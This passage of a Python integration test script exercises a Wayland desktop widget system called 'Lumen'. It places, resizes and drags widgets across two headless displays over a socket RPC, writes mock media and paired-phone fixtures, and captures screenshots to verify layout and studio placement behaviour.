        _wait_until(lambda: _widget_rpc(sock_path)['desktop_enabled'] is False, timeout=4.0)
        assert all(not w['visible'] for w in _widget_rpc(sock_path)['widgets'])
        _widget_rpc(sock_path, {'op': 'set_desktop_enabled', 'enabled': True})
        _wait_until(lambda: _widget_rpc(sock_path)['desktop_enabled'] is True, timeout=4.0)

        Path('/out/show-settings').write_text('desktop\n', encoding='utf-8')
        _wait_until(
            lambda: subprocess.run(
                ['wlrctl', 'toplevel', 'find', 'app_id:LumenSettings'],
                capture_output=True, check=False,
            ).returncode == 0,
            timeout=12.0,
        )
        time.sleep(0.9)
        _grim(shots_dir / 'widgets-settings-desktop-dock.png')
        subprocess.run(['wlrctl', 'toplevel', 'close', 'app_id:LumenSettings'], check=False)
        time.sleep(0.4)

        # 8. Purposeful Lifetime on removal: remove all widgets -> LumenWidgets exits (0 processes)!
        final_snap = _widget_rpc(sock_path)
        for wm in final_snap['widgets']:
            _widget_rpc(sock_path, {'op': 'widget_remove', 'widget_id': wm['widget_id']})
        _wait_until(lambda: _pgrep_widgets() == [], timeout=8.0)

        # 8b. Phase 3 Live Wayland Verification: Now Playing (MPRIS2), Paired Phone (Continuity)
        #     & Direct Wallpaper Drag-to-Pin Drop Zone!
        (run_dir / 'lumen-mpris-test.json').write_text(json.dumps({
            'title': 'Blue in Green',
            'artist': 'Miles Davis',
            'album': 'Kind of Blue',
            'playing': True,
            'progress': 44,
        }), encoding='utf-8')
        (run_dir / 'lumen-continuity-widget-test.json').write_text(json.dumps({
            'device_id': 'pixel-9-pro',
            'device': 'Pixel 9',
            'battery': 88,
            'status': 'Connected · 5G',
            'hotspot_active': False,
            'recent_file': 'IMG_4821.jpg',
        }), encoding='utf-8')
        _widget_rpc(sock_path, {'op': 'place_template', 'template_id': 'now-playing', 'customize_first': False})
        _widget_rpc(sock_path, {'op': 'place_template', 'template_id': 'continuity-phone', 'customize_first': False})
        _wait_until(lambda: len(_pgrep_widgets()) == 1, timeout=8.0)
        p3_snap = _widget_rpc(sock_path)
        np_wid = next(w['widget_id'] for w in p3_snap['widgets'] if 'Playing' in w['name'])
        phone_wid = next(w['widget_id'] for w in p3_snap['widgets'] if 'Phone' in w['name'] or 'Pixel' in json.dumps(w))
        _widget_rpc(sock_path, {'op': 'widget_resize', 'widget_id': np_wid, 'size': 'wide'})
        _widget_rpc(sock_path, {'op': 'widget_move', 'widget_id': np_wid, 'x': 1056, 'y': 60})
        _widget_rpc(sock_path, {'op': 'widget_resize', 'widget_id': phone_wid, 'size': 'large'})
        _widget_rpc(sock_path, {'op': 'widget_move', 'widget_id': phone_wid, 'x': 1056, 'y': 252})
        _widget_rpc(sock_path, {'op': 'wallpaper_drop_wake', 'active': True, 'paths': ['/desktop/FieldNotes.md']})
        _wait_until(lambda: _widget_rpc(sock_path)['wallpaper_drop_active'] is True, timeout=4.0)
        time.sleep(0.8)
        _grim(shots_dir / 'widgets-phase3-media-continuity-drop.png')
        _widget_rpc(sock_path, {'op': 'wallpaper_drop_wake', 'active': False})
        _wait_until(lambda: _widget_rpc(sock_path)['wallpaper_drop_active'] is False, timeout=4.0)
        for wm in _widget_rpc(sock_path)['widgets']:
            _widget_rpc(sock_path, {'op': 'widget_remove', 'widget_id': wm['widget_id']})
        _wait_until(lambda: _pgrep_widgets() == [], timeout=8.0)

        # 2x Fractional/HiDPI Output Verification on AppKit
        subprocess.run(['wlr-randr', '--output', 'HEADLESS-1', '--custom-mode', '2240x1400', '--scale', '2'], check=True)
        _widget_rpc(sock_path, {'op': 'place_template', 'template_id': 'someones-sky', 'customize_first': False})
        _widget_rpc(sock_path, {'op': 'place_template', 'template_id': 'daily-question', 'customize_first': False})
        _wait_until(lambda: len(_pgrep_widgets()) == 1, timeout=8.0)
        time.sleep(1.0)
        _grim(shots_dir / 'widgets-desktop-2x.png')

    finally:
        shell_proc.terminate()
        try:
            shell_proc.wait(timeout=5.0)
        except subprocess.TimeoutExpired:
            shell_proc.kill()


def run_display_integration(shots_dir: Path) -> None:
    """Drag cards between two displays with a held pointer, then place and move them from the studio."""
    out_dir = Path(os.environ['LUMEN_OUT'])
    sock_path = Path(os.environ['LUMEN_RUN']) / 'lumen-widgets.sock'
    left, right = 'HEADLESS-1', 'HEADLESS-2'  # 1920 x 1080 at 0,0 and 1536 x 960 at 1920,0
    origin = {left: 0, right: 1920}
    shell_proc = subprocess.Popen(['/usr/bin/python3', '-Bu', '/desktop/shell.py'],
                                  stdout=open(out_dir / 'shell.log', 'w', encoding='utf-8'), stderr=subprocess.STDOUT)
    pointer = subprocess.Popen(['/usr/bin/python3', '-B', '/desktop/pointer.py'], stdin=subprocess.PIPE, text=True)

    def send(command: str) -> None:
        print(command, file=pointer.stdin, flush=True)

    def move(x: float, y: float) -> tuple[float, float]:
        """pointer.py spreads a 1600 x 1000 range over the whole 3456 x 1080 layout. Returns the exact point."""
        px, py = round(x * 1600 / 3456), round(y * 1000 / 1080)
        send(f'{px} {py}')
        return px * 3456 / 1600, py * 1080 / 1000

    def click(x: float, y: float) -> None:
        move(x, y)
        time.sleep(0.15)
        send('down')
        time.sleep(0.06)
        send('up')
        time.sleep(0.5)

    def widget(wid: str) -> dict:
        return next(w for w in _widget_rpc(sock_path)['widgets'] if w['widget_id'] == wid)

    def pixels(x: float, y: float, w: int, h: int) -> bytes:
        return subprocess.run(['grim', '-t', 'ppm', '-g', f'{int(x)},{int(y)} {w}x{h}', '-'],
                              capture_output=True, check=True).stdout

    def changed(before: bytes, after: bytes) -> float:
        return sum(a != b for a, b in zip(before, after)) / len(before)

    def drag(wid: str, points: list[tuple[float, float]], *, pace: float = 0.02, held=None) -> None:
        """Hold the card, visit each global point, and check that it lands in the cell under the pointer."""
        row = widget(wid)
        start = move(origin[row['output']] + row['x'] + 60, row['y'] + 120)
        time.sleep(0.25)
        send('down')
        time.sleep(0.1)
        grab = (start[0] - origin[row['output']] - row['x'], start[1] - row['y'])
        at = start
        for target in points:
            for step in range(1, 25):
                here = move(at[0] + (target[0] - at[0]) * step / 24, at[1] + (target[1] - at[1]) * step / 24)
                time.sleep(pace)
            at = target
        time.sleep(0.4)
        if held:
            held()
        send('up')
        output = left if here[0] < 1920 else right
        width, height = (1920, 1080) if output == left else (1536, 960)
        gap = widgets.GRID_GAP
        top = widgets.PANEL_RESERVATION + gap
        cols = (width - row['width'] - 2 * gap) // gap
        rows = (height - widgets.DOCK_RESERVATION - row['height'] - gap - top) // gap
        want = (min(gap + cols * gap, max(gap, here[0] - origin[output] - grab[0])),
                min(top + rows * gap, max(top, here[1] - grab[1])))

        def landed() -> bool:
            now = widget(wid)
            on_grid = (now['x'] - gap) % gap == 0 and (now['y'] - top) % gap == 0
            # Within half a cell, plus a unit for rounding when the pointer is between two cells.
            return (now['output'] == output and on_grid
                    and abs(now['x'] - want[0]) <= gap / 2 + 1 and abs(now['y'] - want[1]) <= gap / 2 + 1)

        try:
            _wait_until(landed, timeout=3.0)
        except AssertionError:
            now = widget(wid)
            raise AssertionError(f'Expected {output} near {want}, got {now["output"]} {(now["x"], now["y"])}') from None
        time.sleep(0.4)

    try:
        _wait_until(lambda: (out_dir / 'ready').exists() and sock_path.exists(), timeout=20.0)
        _wait_until(lambda: subprocess.run(['wlrctl', 'toplevel', 'find', 'app_id:LumenEditor'],
                                           capture_output=True, check=False).returncode == 0, timeout=12.0)
        subprocess.run(['wlrctl', 'toplevel', 'minimize', 'app_id:LumenEditor'], check=True)
        outputs = _wait_until(lambda: (lambda o: o if len(o) == 2 and o[1]['x'] else None)(
            _widget_rpc(sock_path)['outputs']), timeout=8.0)
        assert [(o['name'], o['x'], o['width']) for o in outputs] == [(left, 0, 1920), (right, 1920, 1536)], outputs

        _widget_rpc(sock_path, {'op': 'place_template', 'template_id': 'someones-sky', 'output': right})
        wid = _widget_rpc(sock_path)['widgets'][0]['widget_id']
        row = widget(wid)
        assert row['output'] == right, row
        _widget_rpc(sock_path, {'op': 'widget_move', 'widget_id': wid, 'output': right, 'x': 408, 'y': 252})
        _wait_until(lambda: len(_pgrep_widgets()) == 1, timeout=10.0)
        time.sleep(1.5)
        _grim(shots_dir / 'widgets-displays-before.png')
        host = _pgrep_widgets()

        # Leftwards across the shared edge. While held, the card itself is on the other display.
        target = (900.0, 500.0)
        area = (target[0] - 40, target[1] - 100, 120, 120)
        empty = pixels(*area)

        def held() -> None:
            _grim(shots_dir / 'widgets-displays-dragging.png')
            assert widget(wid)['output'] == right, 'The move was committed before the release'
            assert changed(empty, pixels(*area)) > 0.5, 'No card under the pointer on the other display'

        drag(wid, [(1950, 420), target], held=held)
        _grim(shots_dir / 'widgets-displays-dropped.png')
        assert widget(wid)['output'] == left
        row = widget(wid)
        assert changed(pixels(1920 + 408, 252, 168, 168), pixels(row['x'], row['y'], 168, 168)) > 0.1
        # Back over the edge and home again in one hold, then through the gap below the shorter display.
        drag(wid, [(2300, 300), (700, 600)])
        assert widget(wid)['output'] == left
        drag(wid, [(1900, 1040), (2400, 1040), (2500, 700)])
        assert widget(wid)['output'] == right
        # Motion queued faster than the card can follow must not overshoot, on one display or across two.
        for points in ([(2900, 400)], [(2200, 500), (3000, 300)], [(400, 400)], [(1500, 800), (300, 300)], [(3000, 500)]):
            drag(wid, points, pace=0.0)
        # The far corner stays inside the panel, dock and edges.
        drag(wid, [(3455, 1079)])
        assert _pgrep_widgets() == host, 'The widget host restarted during a drag'

        # A new widget goes where the studio is, or where its display list says.
        _widget_rpc(sock_path, {'op': 'studio_open', 'mode': 'browse'})
        _wait_until(lambda: subprocess.run(['wlrctl', 'toplevel', 'find', 'app_id:LumenWidgets'],
                                           capture_output=True, check=False).returncode == 0, timeout=10.0)
        time.sleep(1.0)
        _grim(shots_dir / 'widgets-displays-studio.png')
        (out_dir / 'studio.json').write_text(json.dumps(_widget_rpc(sock_path)['placement_output']))
        app = _wait_until(_find_atspi_widgets_app, timeout=8.0)

        def button(match: str):
            found: list = []
            _collect_atspi_buttons(app, found)
            node = next((node for name, node in found if match in name), None)
            assert node is not None, f'{match!r} not in {[name for name, _ in found]}'
            return node

        home = _widget_rpc(sock_path)['placement_output']
        other = right if home == left else left
        before = {w['widget_id'] for w in _widget_rpc(sock_path)['widgets']}

        def added() -> dict:
            new = _wait_until(lambda: [w for w in _widget_rpc(sock_path)['widgets'] if w['widget_id'] not in before], timeout=4.0)
            before.update(w['widget_id'] for w in new)
            return new[0]

        assert button('Add ').get_action_iface().do_action(0)
        assert added()['output'] == home
        node = button('Place new widgets on')
        assert node.get_action_iface().do_action(0)
        time.sleep(0.4)
        _grim(shots_dir / 'widgets-displays-choice.png')
        # The list opens on the current display. Both directions are safe: it does not wrap.
        subprocess.run(['wtype', '-s', '300', '-k', 'Down' if other == right else 'Up', '-s', '100', '-k', 'Return'], check=True)
        time.sleep(0.5)
        assert button('Add ').get_action_iface().do_action(0)
        assert added()['output'] == other

        _widget_rpc(sock_path, {'op': 'studio_mode', 'mode': 'installed'})
        time.sleep(0.6)
        _grim(shots_dir / 'widgets-displays-installed.png')
        first = _widget_rpc(sock_path)['widgets'][0]
        assert button(f'Move {first["name"]} to').get_action_iface().do_action(0)
        _wait_until(lambda: widget(first['widget_id'])['output'] != first['output'], timeout=4.0)
        _widget_rpc(sock_path, {'op': 'studio_mode', 'mode': 'create'})
        time.sleep(0.6)
        _grim(shots_dir / 'widgets-displays-create.png')
    finally:
        pointer.stdin.close()
        pointer.wait(5)
        shell_proc.terminate()
        try:
            shell_proc.wait(timeout=5.0)
        except subprocess.TimeoutExpired:
            shell_proc.kill()


if __name__ == '__main__':
    mode = sys.argv[1] if len(sys.argv) > 1 else 'unit'
    if mode == 'unit':
        if len(sys.argv) > 2:
            WidgetArchitectureUnitTests.shots_dir = Path(sys.argv[2])
        suite = unittest.defaultTestLoader.loadTestsFromTestCase(WidgetArchitectureUnitTests)
        res = unittest.TextTestRunner(verbosity=2).run(suite)
        raise SystemExit(0 if res.wasSuccessful() else 1)
    elif mode == 'wayland':
        ui = sys.argv[2] if len(sys.argv) > 2 else 'appkit'
        sdir = Path(sys.argv[3]) if len(sys.argv) > 3 else Path('/tmp')
        run_wayland_integration(ui, sdir)
    elif mode == 'displays':
        run_display_integration(Path(sys.argv[2]))
    else:
        raise SystemExit(f'Unknown test mode: {mode}')
